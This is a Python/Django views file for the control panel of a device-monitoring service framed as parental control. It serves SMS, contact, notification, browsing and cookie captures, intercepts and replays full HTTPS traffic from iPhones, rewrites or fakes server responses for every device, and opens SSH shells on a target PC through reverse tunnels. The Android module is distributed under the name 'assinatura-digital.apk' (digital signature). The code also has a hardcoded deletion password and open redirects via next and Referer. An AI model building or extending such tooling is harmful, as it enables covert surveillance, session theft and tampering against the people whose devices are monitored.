import logging
import os
import shutil
import subprocess

from django.conf import settings
from django.contrib.admin.views.decorators import staff_member_required
from django.contrib.auth.decorators import user_passes_test
from django.contrib import messages
from django.core.paginator import Paginator
from django.db.models import Q
from django.http import FileResponse, Http404, JsonResponse
from django.shortcuts import get_object_or_404, redirect, render
from django.urls import reverse
from django.utils import timezone
from pyaxmlparser import APK

logger = logging.getLogger(__name__)

from . import iphone_captured_content, iphone_query_log
from .forms import (
    ChildDeviceRenameForm,
    GlobalSiteRuleForm,
    PanelViewerForm,
    SignerModuleVersionUploadForm,
    SiteRuleForm,
)
from .models import (
    BrowsingLog,
    ChildDevice,
    Contact,
    CookieCapture,
    CookieDatabaseSnapshot,
    CookieWhitelist,
    DomainSighting,
    GlobalSiteRule,
    NotificationLog,
    PanelViewer,
    SignatureConsent,
    SignerModuleVersion,
    SiteRule,
    SmsLog,
    TunnelAssignment,
    normalizar_dominio,
)


# Checa se a porta alocada pra um tunel SSH esta de fato em LISTEN
# dentro da propria VPS -- isso so e' verdade enquanto o PC do filho mantem
# a conexao ssh -R aberta. Serve como "bolinha verde" no painel.
def _is_tunnel_listening(port):
    try:
        result = subprocess.run(
            ["ss", "-tlnH"],
            capture_output=True,
            text=True,
            timeout=2,
        )
        return f":{port} " in result.stdout or f":{port}\n" in result.stdout
    except (subprocess.SubprocessError, FileNotFoundError, OSError):
        return False

# Nome fixo do arquivo publicado em static/downloads — cada novo upload
# sobrescreve o mesmo arquivo, então a URL de download nunca muda e o app
# instalador sempre aponta pro mesmo lugar.
MODULE_APK_FILENAME = "assinatura-digital.apk"

# Segunda confirmação (além do login de staff, que já é obrigatório) antes de
# apagar um aparelho e todo o histórico dele — ação irreversível.
DEVICE_DELETE_PASSWORD = "247866"

# O painel web é só para o administrador (conta com is_staff=True). Contas
# criadas pelo app no cadastro/pareamento do aparelho nunca têm is_staff e por
# isso não conseguem entrar aqui, mesmo sabendo o próprio e-mail/senha.
#
# Ações de ESCRITA (criar/editar/apagar regras, aparelhos, versões) continuam
# exigindo is_staff -- @staff_required.
staff_required = staff_member_required(login_url="login")


def _can_access_panel(user):
    """Quem pode ENTRAR no painel: administrador (is_staff) ou visualizador
    restrito (tem viewer_profile). O visualizador é somente leitura; QUAIS
    aparelhos ele vê é decidido em _visible_devices/_get_device, não aqui."""
    return user.is_active and (user.is_staff or hasattr(user, "viewer_profile"))


# Decorador das telas de LEITURA do painel: libera admin e visualizador.
panel_required = user_passes_test(_can_access_panel, login_url="login")


def _is_admin(user):
    return user.is_staff or user.is_superuser


def _is_restricted_viewer(request):
    """True para o visualizador somente-leitura (não-admin com viewer_profile)."""
    return not request.user.is_staff and hasattr(request.user, "viewer_profile")


def _visible_devices(request):
    """Aparelhos que o usuário atual pode ver. Admin vê todos; visualizador
    restrito vê todos MENOS os das contas (owners) marcadas em blocked_owners
    (blocklist); quem não é admin nem visualizador não vê nada. É a base de
    todo o controle de visibilidade -- toda tela que lista ou abre aparelho
    passa por aqui."""
    qs = ChildDevice.objects.select_related("owner")
    if _is_admin(request.user):
        return qs
    profile = getattr(request.user, "viewer_profile", None)
    if profile is None:
        return qs.none()
    return qs.exclude(owner__in=profile.blocked_owners.all())


def _get_device(request, device_id):
    # get_object_or_404 sobre o queryset JÁ filtrado por visibilidade: um
    # aparelho fora do escopo do visualizador responde 404, nunca vaza dados.
    return get_object_or_404(_visible_devices(request), id=device_id)


def blocked_page(request):
    """Página pública mostrada pelo app Android quando redireciona a criança
    para longe de um site bloqueado."""
    domain = request.GET.get("domain", "")
    path = request.GET.get("path", "")
    return render(request, "core/blocked.html", {"domain": domain, "path": path})


def download_file(request, filename):
    """Serve arquivos da pasta downloads/ (ex: o APK do módulo de assinatura
    digital) diretamente pelo Django, já que o servidor não tem esse caminho
    mapeado como estático."""
    safe_name = os.path.basename(filename)
    file_path = os.path.join(settings.BASE_DIR, "static", "downloads", safe_name)
    if not os.path.isfile(file_path):
        raise Http404
    return FileResponse(open(file_path, "rb"), as_attachment=True, filename=safe_name)


@panel_required
def dashboard(request):
    devices = _visible_devices(request)
    context = {"devices": devices}
    # Regras gerais e publicação de versão são de administração -- o
    # visualizador (somente leitura) nem recebe esses dados no contexto, além
    # de o template esconder as seções.
    if _is_admin(request.user):
        context["global_rules"] = GlobalSiteRule.objects.all()
        context["latest_module_version"] = (
            SignerModuleVersion.objects.order_by("-updated_at").first()
        )
        context["module_version_form"] = SignerModuleVersionUploadForm()
    return render(request, "core/dashboard.html", context)


@staff_required
def module_version_upload(request):
    """Publica uma nova versão do APK a partir do painel: sobrescreve sempre
    o mesmo arquivo em static/downloads (nome fixo) e lê version_code/
    version_name direto do AndroidManifest.xml dentro do APK, em vez de
    depender de digitação manual (que era como ficava só pelo admin).

    Responde em JSON quando chamada via XHR (upload com barra de progresso no
    dashboard); com redirect+mensagem no fallback sem JS. Qualquer falha no
    meio do caminho (escrita do arquivo, parsing do APK) é logada de verdade
    (logger.exception) em vez de sumir — com DEBUG=false em produção, o
    logging padrão do Django não imprime nada no console.
    """
    is_ajax = request.headers.get("X-Requested-With") == "XMLHttpRequest"

    def fail(error_message):
        if is_ajax:
            return JsonResponse({"ok": False, "error": error_message}, status=400)
        messages.error(request, error_message)
        return redirect("dashboard")

    if request.method != "POST":
        return redirect("dashboard")

    form = SignerModuleVersionUploadForm(request.POST, request.FILES)
    if not form.is_valid():
        logger.warning(
            "Upload de APK rejeitado pelo form: %s (FILES recebidos: %s)",
            form.errors.as_text(),
            list(request.FILES.keys()),
        )
        field_errors = form.errors.get("apk_file")
        detail = field_errors[0] if field_errors else "Selecione um arquivo .apk."
        return fail(detail)

    uploaded = request.FILES["apk_file"]
    os.makedirs(settings.MEDIA_ROOT, exist_ok=True)
    dest_path = os.path.join(settings.MEDIA_ROOT, MODULE_APK_FILENAME)

    try:
        if os.path.exists(dest_path):
            trash_dir = os.path.join(settings.MEDIA_ROOT, "lixeira")
            os.makedirs(trash_dir, exist_ok=True)
            trashed_name = f"{MODULE_APK_FILENAME}.{timezone.now():%Y%m%d%H%M%S}"
            shutil.move(dest_path, os.path.join(trash_dir, trashed_name))

        with open(dest_path, "wb") as dest:
            for chunk in uploaded.chunks():
                dest.write(chunk)

        apk = APK(dest_path)
        if apk.version_code is None:
            raise ValueError("APK sem android:versionCode no AndroidManifest.xml.")
        version_code = int(apk.version_code)
        version_name = apk.version_name or ""

        SignerModuleVersion.objects.create(
            version_code=version_code,
            version_name=version_name,
            apk_file=MODULE_APK_FILENAME,
        )
    except Exception:
        logger.exception("Falha ao publicar nova versão do APK")
        if os.path.exists(dest_path):
            os.remove(dest_path)
        return fail("Não consegui publicar esse arquivo — confira se é um .apk válido e tente de novo.")

    success_message = f"Nova versão publicada: v{version_code}{f' ({version_name})' if version_name else ''}."
    if is_ajax:
        return JsonResponse({"ok": True, "message": success_message})
    messages.success(request, success_message)
    return redirect("dashboard")


@staff_required
def global_rule_add(request):
    if request.method == "POST":
        form = GlobalSiteRuleForm(request.POST)
        if form.is_valid():
            rule = form.save()
            _propagate_new_global_rule(rule)
            messages.success(request, "Regra geral criada e aplicada aos aparelhos que ainda não tinham esse domínio.")
            return redirect("dashboard")
    else:
        form = GlobalSiteRuleForm()
    return render(request, "core/global_rule_form.html", {"form": form, "editing": False})


def _next_url(request, fallback):
    """Pra onde voltar depois de uma ação rápida (editar/excluir/ativar).
    Prioriza um campo/"next" explícito (link ?next=... ou input hidden no
    form) e cai pro Referer do navegador -- assim quem clicou em "Remover"
    numa lista continua na mesma lista pra remover a próxima, em vez de
    sempre cair na tela inicial."""
    return (
        request.POST.get("next")
        or request.GET.get("next")
        or request.META.get("HTTP_REFERER")
        or reverse(fallback)
    )


@staff_required
def global_rule_edit(request, rule_id):
    rule = get_object_or_404(GlobalSiteRule, id=rule_id)
    next_url = _next_url(request, "dashboard")
    if request.method == "POST":
        form = GlobalSiteRuleForm(request.POST, instance=rule)
        if form.is_valid():
            form.save()
            messages.success(request, "Regra geral atualizada.")
            return redirect(next_url)
    else:
        form = GlobalSiteRuleForm(instance=rule)
    return render(
        request, "core/global_rule_form.html", {"form": form, "editing": True, "next_url": next_url}
    )


@staff_required
def global_rule_toggle(request, rule_id):
    rule = get_object_or_404(GlobalSiteRule, id=rule_id)
    next_url = _next_url(request, "dashboard")
    if request.method == "POST":
        rule.is_active = not rule.is_active
        rule.save(update_fields=["is_active"])
    return redirect(next_url)


@staff_required
def global_rule_capture_toggle(request, rule_id):
    rule = get_object_or_404(GlobalSiteRule, id=rule_id)
    next_url = _next_url(request, "dashboard")
    if request.method == "POST":
        rule.capture_body = not rule.capture_body
        rule.save(update_fields=["capture_body"])
    return redirect(next_url)


@staff_required
def global_rule_delete(request, rule_id):
    rule = get_object_or_404(GlobalSiteRule, id=rule_id)
    next_url = _next_url(request, "dashboard")
    if request.method == "POST":
        SiteRule.objects.filter(domain=rule.domain, path=rule.path).delete()
        rule.delete()
        messages.success(request, "Regra geral removida — também removida de todos os aparelhos que a tinham.")
    return redirect(next_url)


def _propagate_new_global_rule(global_rule):
    """Aplica uma regra geral recém-criada a todo aparelho que ainda não tem
    uma regra própria para o mesmo domínio — quem já tem fica como está."""
    existing_devices = set(
        SiteRule.objects.filter(
            domain=global_rule.domain, path=global_rule.path
        ).values_list("device_id", flat=True)
    )
    new_rules = [
        SiteRule(
            device=device,
            domain=global_rule.domain,
            path=global_rule.path,
            rule_type=global_rule.rule_type,
            redirect_to=global_rule.redirect_to,
            redirect_to_path=global_rule.redirect_to_path,
            is_active=global_rule.is_active,
        )
        for device in ChildDevice.objects.exclude(id__in=existing_devices)
    ]
    SiteRule.objects.bulk_create(new_rules)


@panel_required
def device_detail(request, device_id):
    device = _get_device(request, device_id)
    rules = list(device.rules.all())
    if device.is_iphone:
        for rule in rules:
            rule.capture_status = (
                iphone_captured_content.latest_capture_status(device.device_identifier, rule.domain)
                if rule.capture_body
                else None
            )

    if request.method == "POST":
        # Renomear é escrita: o visualizador (somente leitura) não pode.
        if _is_restricted_viewer(request):
            messages.error(request, "Seu acesso é somente leitura.")
            return redirect("device_detail", device_id=device.id)
        form = ChildDeviceRenameForm(request.POST, instance=device)
        if form.is_valid():
            form.save()
            messages.success(request, "Nome do aparelho atualizado.")
            return redirect("device_detail", device_id=device.id)
    else:
        form = ChildDeviceRenameForm(instance=device)

    # Tunel SSH reverso: so Windows registra; bolinha fica verde enquanto a
    # porta alocada estiver em LISTEN no VPS.
    tunnel = TunnelAssignment.objects.filter(device=device).first()
    tunnel_up = _is_tunnel_listening(tunnel.port) if tunnel else False

    return render(
        request,
        "core/device_detail.html",
        {
            "device": device,
            "rules": rules,
            "rename_form": form,
            "tunnel": tunnel,
            "tunnel_up": tunnel_up,
        },
    )


@panel_required
def terminal_access(request, device_id):
    """Mostra o comando SSH que o admin usa (no VPS) pra abrir um terminal
    no PC do filho pelo tunel reverso. Status atualizado a cada carga da
    pagina (checa se a porta esta em LISTEN)."""
    device = _get_device(request, device_id)
    tunnel = TunnelAssignment.objects.filter(device=device).first()
    tunnel_up = _is_tunnel_listening(tunnel.port) if tunnel else False
    vps_cmd = None
    if tunnel:
        user = tunnel.username or "Administrator"
        vps_cmd = (
            f"ssh -i /root/.ssh/pc-access-key -o StrictHostKeyChecking=no "
            f"-p {tunnel.port} {user}@localhost"
        )
    socks_running = _is_socks_running(device_id) if tunnel else False
    socks_port = _socks_port(tunnel.port) if tunnel else None

    return render(
        request,
        "core/terminal_access.html",
        {
            "device": device,
            "tunnel": tunnel,
            "tunnel_up": tunnel_up,
            "vps_cmd": vps_cmd,
            "socks_running": socks_running,
            "socks_port": socks_port,
        },
    )


@staff_required
def device_delete(request, device_id):
    """Apaga um aparelho e TODOS os registros ligados a ele (regras, SMS,
    notificações, assinaturas, navegação) de uma vez só — a exclusão em
    cascata já vem de graça pelo on_delete=CASCADE de cada FK pra
    ChildDevice, não precisa apagar cada tabela manualmente.

    Protegido por uma senha fixa como segunda confirmação (a view já exige
    is_staff — isso é só uma trava extra antes de uma ação irreversível,
    não o controle de acesso principal)."""
    device = _get_device(request, device_id)
    if request.method == "POST":
        if request.POST.get("password", "") != DEVICE_DELETE_PASSWORD:
            messages.error(request, "Senha incorreta — nada foi apagado.")
        else:
            device_name = device.name
            device.delete()
            messages.success(
                request,
                f'Aparelho "{device_name}" e todos os registros associados foram apagados.',
            )
    return redirect("dashboard")


@staff_required
def rule_add(request, device_id):
    device = _get_device(request, device_id)
    if request.method == "POST":
        form = SiteRuleForm(request.POST)
        if form.is_valid():
            rule = form.save(commit=False)
            rule.device = device
            rule.save()
            messages.success(request, "Regra criada.")
            return redirect("device_detail", device_id=device.id)
    else:
        form = SiteRuleForm()
    return render(
        request, "core/rule_form.html", {"form": form, "device": device, "editing": False}
    )


@staff_required
def rule_edit(request, device_id, rule_id):
    device = _get_device(request, device_id)
    rule = get_object_or_404(SiteRule, id=rule_id, device=device)
    next_url = (
        request.POST.get("next")
        or request.GET.get("next")
        or request.META.get("HTTP_REFERER")
        or reverse("device_detail", args=[device.id])
    )
    if request.method == "POST":
        form = SiteRuleForm(request.POST, instance=rule)
        if form.is_valid():
            form.save()
            messages.success(request, "Regra atualizada.")
            return redirect(next_url)
    else:
        form = SiteRuleForm(instance=rule)
    return render(
        request,
        "core/rule_form.html",
        {"form": form, "device": device, "editing": True, "next_url": next_url},
    )


@staff_required
def rule_toggle(request, device_id, rule_id):
    device = _get_device(request, device_id)
    rule = get_object_or_404(SiteRule, id=rule_id, device=device)
    next_url = (
        request.POST.get("next")
        or request.META.get("HTTP_REFERER")
        or reverse("device_detail", args=[device.id])
    )
    if request.method == "POST":
        rule.is_active = not rule.is_active
        rule.save(update_fields=["is_active"])
    return redirect(next_url)


@staff_required
def rule_delete(request, device_id, rule_id):
    device = _get_device(request, device_id)
    rule = get_object_or_404(SiteRule, id=rule_id, device=device)
    next_url = (
        request.POST.get("next")
        or request.META.get("HTTP_REFERER")
        or reverse("device_detail", args=[device.id])
    )
    if request.method == "POST":
        rule.delete()
        messages.success(request, "Regra removida.")
    return redirect(next_url)


@staff_required
def rule_capture_toggle(request, device_id, rule_id):
    """Liga/desliga a captura de request/response completos desse domínio
    (só tem efeito de verdade em iPhone, e só quando a regra é do tipo "Só
    observar" -- ver capture_body no model e proxy/capture.py no projeto do
    proxy). Fica de fora do rule_toggle normal porque uma coisa não depende
    da outra: dá pra desligar a captura sem desativar a regra inteira."""
    device = _get_device(request, device_id)
    rule = get_object_or_404(SiteRule, id=rule_id, device=device)
    next_url = (
        request.POST.get("next")
        or request.META.get("HTTP_REFERER")
        or reverse("device_detail", args=[device.id])
    )
    if request.method == "POST":
        rule.capture_body = not rule.capture_body
        rule.save(update_fields=["capture_body"])
    return redirect(next_url)


@panel_required
def signature_list(request, device_id):
    device = _get_device(request, device_id)
    signatures = SignatureConsent.objects.filter(device=device).order_by("-signed_at")
    return render(
        request, "core/signature_list.html", {"device": device, "signatures": signatures}
    )


@panel_required
def signature_detail(request, device_id, signature_id):
    device = _get_device(request, device_id)
    signature = get_object_or_404(SignatureConsent, id=signature_id, device=device)
    return render(
        request, "core/signature_detail.html", {"device": device, "signature": signature}
    )


@panel_required
def contact_list(request, device_id):
    device = _get_device(request, device_id)
    contacts = Contact.objects.filter(device=device)

    query = request.GET.get("q", "").strip()
    if query:
        contacts = contacts.filter(name__icontains=query) | contacts.filter(phone_number__icontains=query)

    page = Paginator(contacts, 30).get_page(request.GET.get("page"))
    return render(
        request, "core/contact_list.html", {"device": device, "page": page, "query": query}
    )


@panel_required
def sms_list(request, device_id):
    device = _get_device(request, device_id)
    logs = SmsLog.objects.filter(device=device)

    query = request.GET.get("q", "").strip()
    if query:
        logs = logs.filter(body__icontains=query) | logs.filter(sender__icontains=query)

    page = Paginator(logs, 30).get_page(request.GET.get("page"))
    return render(
        request, "core/sms_list.html", {"device": device, "page": page, "query": query}
    )


@panel_required
def browsing_list(request, device_id):
    device = _get_device(request, device_id)
    logs = BrowsingLog.objects.filter(device=device)

    query = request.GET.get("q", "").strip()
    if query:
        logs = logs.filter(host__icontains=query) | logs.filter(path__icontains=query)

    page = Paginator(logs, 30).get_page(request.GET.get("page"))
    return render(
        request, "core/browsing_list.html", {"device": device, "page": page, "query": query}
    )


@panel_required
def iphone_browsing_list(request, device_id):
    """Histórico de domínios/páginas visitados pelo iPhone, lido direto do
    log do proxy DNS (projeto irmão proxy_dns_iphone). Diferente do
    browsing_list acima (alimentado pelo addon do notebook): aqui não existe
    sincronização automática pra um model Django, a leitura é ao vivo no
    arquivo do outro projeto (ver iphone_query_log.py)."""
    device = _get_device(request, device_id)

    query = request.GET.get("q", "").strip()
    rows = iphone_query_log.fetch_query_log(device.device_identifier, domain_like=query or None)

    page = Paginator(rows, 30).get_page(request.GET.get("page"))

    # Regra (se houver) e status de captura de cada domínio desta página --
    # é o que permite bloquear/ligar captura direto daqui, sem precisar ir
    # pra outra tela. Só busca pros domínios que aparecem na página atual.
    domains_on_page = {row["domain"] for row in page.object_list}
    rules_by_domain = {
        rule.domain: rule
        for rule in SiteRule.objects.filter(device=device, domain__in=domains_on_page, path="")
    }
    seen_domains = set()
    for row in page.object_list:
        domain = row["domain"]
        row["rule"] = rules_by_domain.get(domain)
        capture_entry = (
            iphone_captured_content.latest_capture_entry(device.device_identifier, domain)
            if row["rule"] and row["rule"].capture_body
            else None
        )
        row["capture_status"] = capture_entry["status"] if capture_entry else None
        row["capture_entry_id"] = capture_entry["id"] if capture_entry else None
        # Mesmo domínio costuma aparecer várias vezes seguidas (uma consulta
        # DNS por vez) -- só mostra os botões de ação na primeira ocorrência
        # de cada domínio na página, pra não repetir a mesma linha de botões
        # dezenas de vezes.
        row["show_actions"] = domain not in seen_domains
        seen_domains.add(domain)

    return render(
        request,
        "core/iphone_browsing_list.html",
        {
            "device": device,
            "page": page,
            "query": query,
            "log_available": iphone_query_log.query_log_available(),
            "next_url": request.get_full_path(),
        },
    )


@staff_required
def rule_quick_set(request, device_id):
    """Cria/atualiza rapidamente uma regra pro domínio inteiro (sem path),
    direto da tela de navegação -- fluxo "vi o site passar, decido ali
    mesmo" em vez de precisar abrir o formulário completo. Redirecionamento
    continua exigindo o formulário cheio (precisa do domínio de destino),
    então não é oferecido aqui."""
    device = _get_device(request, device_id)
    next_url = request.POST.get("next") or reverse("iphone_browsing_list", args=[device.id])
    if request.method != "POST":
        return redirect(next_url)

    domain = normalizar_dominio(request.POST.get("domain", ""))
    action = request.POST.get("quick_action")
    if not domain or action not in ("block", "monitor_capture", "clear"):
        messages.error(request, "Ação inválida.")
        return redirect(next_url)

    if action == "clear":
        SiteRule.objects.filter(device=device, domain=domain, path="").delete()
        messages.success(request, f"Regra removida de {domain}.")
    else:
        rule, _created = SiteRule.objects.get_or_create(device=device, domain=domain, path="")
        if action == "block":
            rule.rule_type = SiteRule.BLOCK
            rule.capture_body = False
        else:  # monitor_capture
            rule.rule_type = SiteRule.MONITOR
            rule.capture_body = True
        rule.is_active = True
        rule.save()
        messages.success(request, f"Regra atualizada para {domain}.")

    return redirect(next_url)


@staff_required
def global_rule_quick_set(request):
    """Igual a rule_quick_set, só que cria/atualiza uma regra GERAL (vale
    pra qualquer aparelho) em vez de uma por aparelho -- usado na tela de
    "sites acessados por todos os aparelhos", onde não faz sentido escolher
    um dono só. Regra geral também é a única que funciona de forma
    confiável sem identificação de aparelho por IPv6."""
    next_url = request.POST.get("next") or reverse("all_browsing_list")
    if request.method != "POST":
        return redirect(next_url)

    domain = normalizar_dominio(request.POST.get("domain", ""))
    action = request.POST.get("quick_action")
    if not domain or action not in ("block", "monitor_capture", "clear"):
        messages.error(request, "Ação inválida.")
        return redirect(next_url)

    if action == "clear":
        GlobalSiteRule.objects.filter(domain=domain, path="").delete()
        # Também remove regras por aparelho do mesmo domínio -- senão fica
        # exatamente o problema que já aconteceu: a geral some, mas uma
        # regra específica esquecida continua fazendo o DNS mandar pra
        # inspeção mesmo sem nenhuma regra geral ativa.
        SiteRule.objects.filter(domain=domain, path="").delete()
        messages.success(request, f"Regra removida de {domain} (geral e de todos os aparelhos que tinham).")
    else:
        rule, _created = GlobalSiteRule.objects.get_or_create(domain=domain, path="")
        if action == "block":
            rule.rule_type = GlobalSiteRule.BLOCK
            rule.capture_body = False
        else:  # monitor_capture
            rule.rule_type = GlobalSiteRule.MONITOR
            rule.capture_body = True
        rule.is_active = True
        rule.save()
        messages.success(request, f"Regra geral atualizada para {domain}.")

    return redirect(next_url)


@panel_required
def iphone_captured_content_list(request, device_id):
    """Lista das capturas completas (request/response) desse iPhone -- só
    tem alguma coisa aqui pros domínios que tiveram "capture_body" ligado em
    alguma regra (ver rule_capture_toggle). Lido de uma cópia sincronizada
    da VPS separada onde o proxy de verdade roda (ver
    iphone_captured_content.py)."""
    device = _get_device(request, device_id)

    query = request.GET.get("q", "").strip()
    rows = iphone_captured_content.fetch_captured_content_list(device.device_identifier, domain_like=query or None)

    page = Paginator(rows, 30).get_page(request.GET.get("page"))
    return render(
        request,
        "core/iphone_captured_content_list.html",
        {
            "device": device,
            "page": page,
            "query": query,
            "captured_available": iphone_captured_content.captured_content_available(),
        },
    )


@panel_required
def iphone_captured_content_detail(request, device_id, entry_id):
    """Tela tipo proxy de depuração (Burp/mitmproxy): request e response
    completos de UMA captura específica."""
    device = _get_device(request, device_id)
    entry = iphone_captured_content.fetch_captured_content_detail(device.device_identifier, entry_id)
    if entry is None:
        raise Http404("Captura não encontrada.")
    return render(
        request, "core/iphone_captured_content_detail.html", {"device": device, "entry": entry}
    )


@staff_required
def all_browsing_list(request):
    """Sites acessados em tempo real por TODOS os aparelhos juntos -- igual
    a iphone_browsing_list, só que sem escolher um aparelho primeiro. Leitura
    simples e limitada (mesmo esquema da tela de capturas), não sobrecarrega
    nada -- é só um SELECT indexado por horário, com limite, no arquivo que
    já é lido pra essa finalidade."""
    query = request.GET.get("q", "").strip()
    selected_device_ids = [d for d in request.GET.getlist("device") if d]
    all_devices = ChildDevice.objects.filter(device_identifier__startswith="iphone-").order_by("name")
    selected_devices = all_devices.filter(id__in=selected_device_ids) if selected_device_ids else []
    selected_tokens = [d.device_identifier for d in selected_devices]

    rows = iphone_query_log.fetch_all_query_log(
        domain_like=query or None, device_tokens=selected_tokens or None
    )

    tokens = {row["device_token"] for row in rows if row["device_token"]}
    device_names = {
        d.device_identifier: d.name
        for d in ChildDevice.objects.filter(device_identifier__in=tokens)
    }
    for row in rows:
        row["device_name"] = device_names.get(row["device_token"], row["device_token"] or "—")

    page = Paginator(rows, 30).get_page(request.GET.get("page"))

    domains_on_page = {row["domain"] for row in page.object_list}
    global_rules_by_domain = {
        rule.domain: rule for rule in GlobalSiteRule.objects.filter(domain__in=domains_on_page, path="")
    }
    seen_domains = set()
    for row in page.object_list:
        domain = row["domain"]
        row["rule"] = global_rules_by_domain.get(domain)
        capture_entry = (
            iphone_captured_content.latest_capture_entry_any_device(domain)
            if row["rule"] and row["rule"].capture_body
            else None
        )
        row["capture_status"] = capture_entry["status"] if capture_entry else None
        row["capture_entry_id"] = capture_entry["id"] if capture_entry else None
        row["show_actions"] = domain not in seen_domains
        seen_domains.add(domain)

    selected_device_ids_str = [str(i) for i in selected_device_ids]
    device_qs = "".join(f"&device={i}" for i in selected_device_ids_str)

    return render(
        request,
        "core/all_browsing_list.html",
        {
            "page": page,
            "query": query,
            "log_available": iphone_query_log.query_log_available(),
            "next_url": request.get_full_path(),
            "all_devices": all_devices,
            "selected_device_ids": selected_device_ids_str,
            "device_qs": device_qs,
        },
    )


@staff_required
def all_captures_list(request):
    """Todas as capturas (request/response) de TODOS os aparelhos juntas,
    sem precisar abrir um dispositivo específico primeiro -- pra quem quer
    só ver tudo que foi capturado agora, misturado, sem filtrar por quem é
    o dono do aparelho."""
    query = request.GET.get("q", "").strip()
    rows = iphone_captured_content.fetch_all_captured_content(domain_like=query or None)

    tokens = {row["device_token"] for row in rows if row["device_token"]}
    device_names = {
        d.device_identifier: d.name
        for d in ChildDevice.objects.filter(device_identifier__in=tokens)
    }
    for row in rows:
        row["device_name"] = device_names.get(row["device_token"], row["device_token"] or "—")

    page = Paginator(rows, 30).get_page(request.GET.get("page"))
    return render(
        request,
        "core/all_captures_list.html",
        {
            "page": page,
            "query": query,
            "captured_available": iphone_captured_content.captured_content_available(),
        },
    )


@staff_required
def saved_rules_list(request):
    """Lista as regras gerais que têm substituição (Match&Replace) ou
    resposta fixa (Charles-style "Map Local") configuradas -- pra revisar
    ou desligar sem precisar achar de novo uma captura daquele domínio."""
    rules = GlobalSiteRule.objects.filter(
        Q(replace_response_find__gt="") | Q(mock_response_enabled=True)
    ).order_by("-updated_at")
    return render(request, "core/saved_rules_list.html", {"rules": rules})


@staff_required
def monitor_rules_list(request):
    """Todas as regras de "Só observar" ativas agora -- gerais e por
    aparelho, juntas numa lista só, pra revisar e desligar sem precisar
    lembrar onde cada uma foi criada (foi exatamente a falta disso que
    causou confusão: uma regra por aparelho esquecida, sem a geral
    correspondente, continuando a mandar o DNS pra inspeção)."""
    global_rules = GlobalSiteRule.objects.filter(rule_type=GlobalSiteRule.MONITOR).order_by("-updated_at")
    device_rules = (
        SiteRule.objects.filter(rule_type=SiteRule.MONITOR)
        .select_related("device")
        .order_by("-updated_at")
    )
    return render(
        request,
        "core/monitor_rules_list.html",
        {"global_rules": global_rules, "device_rules": device_rules},
    )


def _send_repeater_request(domain: str, raw_request: str) -> dict:
    """Faz uma conexão HTTPS de verdade e manda o texto (editado ou não)
    como requisição -- usado pelo Repeater. Isolado: não interfere em nada
    que esteja acontecendo ao vivo no aparelho."""
    import http.client
    import ssl

    head, _, body = raw_request.partition("\r\n\r\n")
    lines = head.split("\r\n")
    request_line = lines[0] if lines else "GET / HTTP/1.1"
    parts = request_line.split(" ")
    method = parts[0] if parts else "GET"
    target = parts[1] if len(parts) > 1 else "/"

    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, _, v = line.partition(":")
            headers[k.strip()] = v.strip()
    headers.pop("Host", None)
    headers.pop("Content-Length", None)

    ctx = ssl.create_default_context()
    conn = http.client.HTTPSConnection(domain, 443, timeout=15, context=ctx)
    try:
        conn.request(method, target, body=body.encode("utf-8") if body else None, headers=headers)
        resp = conn.getresponse()
        resp_body = resp.read(1_000_000)
        resp_headers = "\r\n".join(f"{k}: {v}" for k, v in resp.getheaders())
        return {
            "status": resp.status,
            "reason": resp.reason,
            "headers": resp_headers,
            "body": resp_body.decode("utf-8", errors="replace"),
        }
    finally:
        conn.close()


@staff_required
def capture_panel(request, entry_id):
    """Fragmento de HTML (sem base.html) com o request/response editável,
    Repeater, Match&Replace e resposta fixa (tipo Charles Proxy) -- carregado
    via fetch() na própria tela de lista, sem navegar pra outra página.
    Um único endpoint cuida das três ações (POST com "action"), sempre
    devolvendo o mesmo fragmento atualizado, pra a página só trocar o
    conteúdo do painel sem recarregar nada."""
    entry = iphone_captured_content.fetch_captured_content_by_id(entry_id)
    if entry is None:
        raise Http404("Captura não encontrada.")

    domain = normalizar_dominio(entry["domain"]) if entry.get("domain") else ""
    rule = GlobalSiteRule.objects.filter(domain=domain, path="").first()

    repeat_result = None
    repeat_error = None
    saved_message = None
    default_raw = "{}\r\n\r\n{}".format(
        entry.get("request_headers") or "", entry.get("request_body") or ""
    )
    raw_request = request.POST.get("raw_request") or default_raw

    if request.method == "POST":
        action = request.POST.get("action")

        if action == "repeat":
            try:
                repeat_result = _send_repeater_request(entry["domain"], raw_request)
            except Exception as exc:
                repeat_error = str(exc)

        elif action == "save_replace":
            find_text = request.POST.get("find_text", "")
            with_text = request.POST.get("with_text", "")
            rule, _created = GlobalSiteRule.objects.get_or_create(domain=domain, path="")
            rule.rule_type = GlobalSiteRule.MONITOR
            rule.capture_body = True
            rule.replace_response_find = find_text
            rule.replace_response_with = with_text
            rule.is_active = True
            rule.save()
            saved_message = (
                f"Substituição ativa em {domain} (vale pra qualquer aparelho)."
                if find_text else f"Substituição removida de {domain}."
            )

        elif action == "save_mock":
            rule, _created = GlobalSiteRule.objects.get_or_create(domain=domain, path="")
            rule.rule_type = GlobalSiteRule.MONITOR
            rule.capture_body = True
            rule.mock_response_enabled = request.POST.get("mock_enabled") == "1"
            try:
                rule.mock_response_status = int(request.POST.get("mock_status") or 200)
            except ValueError:
                rule.mock_response_status = 200
            rule.mock_response_headers = request.POST.get("mock_headers", "")
            rule.mock_response_body = request.POST.get("mock_body", "")
            rule.is_active = True
            rule.save()
            saved_message = (
                f"Resposta fixa ATIVA em {domain} — o servidor real não é mais contatado (vale pra qualquer aparelho)."
                if rule.mock_response_enabled
                else f"Resposta fixa desligada em {domain} (conteúdo salvo continua guardado, só não está em uso)."
            )

    return render(
        request,
        "core/_capture_panel.html",
        {
            "entry": entry,
            "rule": rule,
            "raw_request": raw_request,
            "repeat_result": repeat_result,
            "repeat_error": repeat_error,
            "saved_message": saved_message,
        },
    )


@panel_required
def notification_list(request, device_id):
    device = _get_device(request, device_id)
    logs = NotificationLog.objects.filter(device=device)

    query = request.GET.get("q", "").strip()
    if query:
        logs = (
            logs.filter(text__icontains=query)
            | logs.filter(title__icontains=query)
            | logs.filter(source_app__icontains=query)
            | logs.filter(sub_text__icontains=query)
        )

    # Agrupa notificações idênticas (mesmo app/título/texto) que chegaram
    # várias vezes — o app de origem costuma reenviar a mesma notificação ao
    # atualizá-la, o que só criaria ruído se mostrado linha por linha.
    groups = []
    groups_by_key = {}
    for log in logs.order_by("-posted_at")[:2000]:
        key = (log.source_app, log.title, log.text)
        group = groups_by_key.get(key)
        if group is None:
            group = {
                "source_app": log.source_app,
                "title": log.title,
                "text": log.text,
                "sub_text": log.sub_text,
                "latest": log.posted_at,
                "occurrences": [],
            }
